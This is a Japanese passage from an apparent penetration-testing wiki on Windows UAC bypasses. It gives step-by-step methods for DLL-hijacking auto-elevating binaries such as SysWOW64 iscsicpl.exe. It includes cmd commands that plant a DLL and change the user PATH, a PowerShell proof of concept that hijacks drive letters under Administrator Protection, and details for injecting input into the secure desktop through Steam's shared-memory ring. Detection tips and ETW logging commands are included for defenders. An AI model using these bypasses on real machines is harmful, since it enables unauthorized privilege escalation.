**UACME**を見ると、**多くの UAC バイパスが DLL ハイジャックを悪用している**ことがわかります（多くの場合、昇格されたバイナリに、書き込み可能なパスから攻撃者が制御する DLL を読み込ませます）。[DLL ハイジャックの脆弱性の見つけ方については、こちらをお読みください](../windows-local-privilege-escalation/dll-hijacking/index.html)。

1. **自動昇格**するバイナリを見つけます（実行時に高い整合性レベルで動作することを確認してください）。
2. procmon を使い、**DLL ハイジャック**に悪用できる「**NAME NOT FOUND**」イベントを探します。
3. おそらく、書き込み権限のないC:\Windows\System32のような**保護されたパス**に DLL を**書き込む**必要があります。これを回避するには、次の方法があります。
   1. **wusa.exe**：Windows 7、8、8.1。高い整合性レベルで実行されるため、保護されたパス内に CAB ファイルの内容を展開できます。
   2. **IFileOperation**：Windows 10。
4. 保護されたパスに DLL をコピーし、脆弱性のある自動昇格バイナリを実行する**スクリプト**を用意します。

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>別の UAC バイパス手法

**自動昇格バイナリ**が、実行する**バイナリ**または**コマンド**の**名前／パス**を**レジストリ**から**読み取ろう**としているかを監視する手法です（バイナリがこの情報を**実行**するために参照する場合、特に興味深いのは、そのバイナリがこの情報を**HKCU**内から検索する場合です）。

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>`SysWOW64\iscsicpl.exe`とユーザー`PATH`を利用した DLL ハイジャックによる UAC バイパス

32 ビット版の`C:\Windows\SysWOW64\iscsicpl.exe`は**自動昇格**するバイナリで、検索順序を利用して`iscsiexe.dll`を読み込ませることができます。悪意のある`iscsiexe.dll`を**ユーザーが書き込み可能な**フォルダーに配置し、現在のユーザーの`PATH`（たとえば`HKCU\Environment\Path`）を変更してそのフォルダーが検索されるようにできれば、Windows は、昇格された`iscsicpl.exe`プロセス内に攻撃者の DLL を読み込むことがあります。**UAC プロンプトを表示せずに**読み込まれます。<sup>[[1]](#references)[[6]](#references)</sup>

実践的な注意点：
- 現在のユーザーが**Administrators**グループに属していても、UACによって**中整合性**で実行されている場合に有用です。
- このバイパスで該当するのは**SysWOW64**版です。**System32**版は別のバイナリとして扱い、動作を個別に検証してください。
- この手法は**自動昇格**と**DLL検索順序のハイジャック**を組み合わせたものなので、他のUACバイパスで使われるのと同じProcMonワークフローが、欠落しているDLLの読み込みを検証するのに役立ちます。

最小限のフロー：

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

検知のヒント:
- `reg add`や`HKCU\Environment\Path`へのレジストリ書き込みの直後に`C:\Windows\SysWOW64\iscsicpl.exe`が実行された場合にアラートを出します。
- `%TEMP%`や`%LOCALAPPDATA%\Microsoft\WindowsApps`など、**ユーザーが制御できる**場所に`iscsiexe.dll`がないか調査します。
- `iscsicpl.exe`の起動と、予期しない子プロセスや通常のWindowsディレクトリ外からのDLL読み込みを関連付けます。

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>個別に確認する価値のある新しい研究

2024年以降の一部のチェーンは、従来型の`HKCU\Software\Classes`レジストリハイジャックとは異なるものになっています。たとえば、アクティベーションコンテキストキャッシュポイズニングでは、**ドライブのリマップ**と**DLLリダイレクト**を連鎖させ、`ctfmon.exe`などの信頼されたUI／自動昇格バイナリや、後続の`fodhelper.exe`などを介して、中整合性から高整合性へ移行できます。ここで大規模なPoCを重複して掲載する代わりに、以下の簡潔なペイロード例を確認してください。

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Administrator Protection（プレビュー）：ログオンセッションごとのDOSデバイスマップを介したドライブ文字のハイジャック

> [!NOTE]
> 2026年8月時点で、MicrosoftはAdministrator Protectionを引き続き**Insiderプレビュー**として説明しています。2025年10月のロールアウトは撤回され、後日実施予定です。これらのチェーンをテストする前に、**Administrator Protectionを伴うAdmin Approval Mode**が実際に有効であり、デバイスが再起動済みであることを確認してください。標準の25H2バージョン文字列だけでは、この機能が有効である証拠にはなりません。<sup>[[10]](#references)</sup>

Windows 11 25H2プレビュービルドにおける`RAiLaunchAdminProcess`／UIAccessの攻撃対象領域全体については、専用ページを確認してください。

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Windows 11 25H2の「Administrator Protection」は、セッションごとの`\Sessions\0\DosDevices/<LUID>`マップを使うシャドウ管理者トークンを使用します。このディレクトリは、最初の`\??`解決時に`SeGetTokenDeviceMap`によって遅延作成されます。攻撃者がシャドウ管理者トークンを**SecurityIdentification**レベルでのみ偽装すると、攻撃者を**所有者**としてディレクトリが作成され（`CREATOR OWNER`を継承）、`\GLOBAL??`より優先されるドライブ文字リンクを作成できます。<sup>[[7]](#references)</sup>

**手順：**

1. 低い権限のセッションから`RAiProcessRunOnce`を呼び出し、プロンプトなしでシャドウ管理者の`runonce.exe`を起動します。
2. そのプライマリトークンを**識別**トークンに複製し、攻撃者が所有する状態で`\Sessions\0\DosDevices/<LUID>`を強制作成するため、`\??`を開く間にそのトークンを偽装します。
3. そこに攻撃者が制御するストレージを指す`C:`シンボリックリンクを作成します。その後、そのセッション内のファイルシステムアクセスでは`C:`が攻撃者のパスに解決され、プロンプトを表示せずにDLL／ファイルをハイジャックできます。

**PowerShell PoC（NtObjectManager）：**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

プレビュー版ホストでは、Administrator Protection は承認と失敗を、`Microsoft-Windows-LUA` プロバイダーの ETW イベント **15031** および **15032** として記録します。イベントには、要求元 SID、アプリケーションのパス、結果、管理者アカウント、認証方法が含まれるため、繰り返されるエクスプロイトの試行や失敗した UI 操作がテレメトリに記録されないわけではありません。<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>書き込み可能な共有メモリリングを介してセキュアデスクトップに入力を転送する

中整合性のユーザーが入力 IPC に書き込める場合、セキュアデスクトップのヘルパーによって UAC プロンプトが危険にさらされる可能性があります。報告された Steam の設計では、`IClientSecureDesktop::BStartStreaming` が `winsta0\winlogon` 上で SYSTEM として `secure_desktop_capture.exe` を起動します。これは、ユーザーに `GENERIC_ALL` アクセスを許可する `Global\SecureDesktopInput_mem-IPCWrapper` を公開します。ヘルパーはリングのエントリーを読み取り、セキュアデスクトップ上で `SendInput` を呼び出します。これは UIAccess や `PromptOnSecureDesktop` の変更とは異なり、すでにそのデスクトップ上で実行されているプロセスが入力を転送します。クライアントがこのハンドラーに到達する仕組みについては、[サービス IPC のブートストラップ](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc)を参照してください。 <sup>[[15]](#references)[[16]](#references)</sup>

リングには、173 バイトのスロットが 128 個あります。書き込みカウンターと読み取りカウンターはそれぞれ `0x414` と `0x418` にあり、スロット `N` は `0x41c + 173*N` にあります。スロットの先頭バイトを `0` に設定して平文を指定し、その直後に Windows の 40 バイトの `INPUT` をコピーしてから、書き込みカウンターを進めます。同意プロンプトが表示された中整合性の管理者の場合、昇格を要求する実行ファイルを起動した後、キーボードの `Y` キーの押下・解放によって UAC の肯定ボタンを操作できます。ただし、標準ユーザーの資格情報を求めるプロンプトには応答できません。**同意ゲートは引き続き重要です**。ヘルパーが入力を転送するのは、現在の 90 日間の認可期間についてユーザーが `InputEnabled` プロンプトを承認した後に限られます。読み書き可能なマッピングがあるだけでは、入力がプロンプトに届くことの証明にはなりません。制御されたテストの前後で読み取りカウンターを比較してください。<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [LOLBAS：Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft Docs – ユーザー アカウント制御のしくみ](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – UAC バイパス手法集](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – UAC バイパス互換性スキャナーおよびランチャー](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI、AI を採用して PowerShell バックドアを生成](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operation TrueChaos：東南アジア政府機関を標的としたゼロデイ攻撃](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Windows Administrator Protection のバイパス](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – SilentCleanup タスクを使用した UAC のバイパス](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – UnifiedConsent、TabTip、Narrator の「常に通知」バイパス](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – 管理者保護](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – .NETからローカルWindows RPCサーバーを呼び出す](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte、署名済みWindowsカーネルルートキットでCoolClientを強化](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT：スパイ、窃取、恐怖をもたらすために作られた、完全に検出不能なWindowsトロイの木馬](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – バルブを回す](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – Turning the ValveのPoC](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [QuickAssist UAC バイパスのオリジナル PoC](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Microsoft Edge WebView2 の BrowserExecutableFolder ポリシー](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – UI Access の悪用による Administrator Protection のバイパス](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
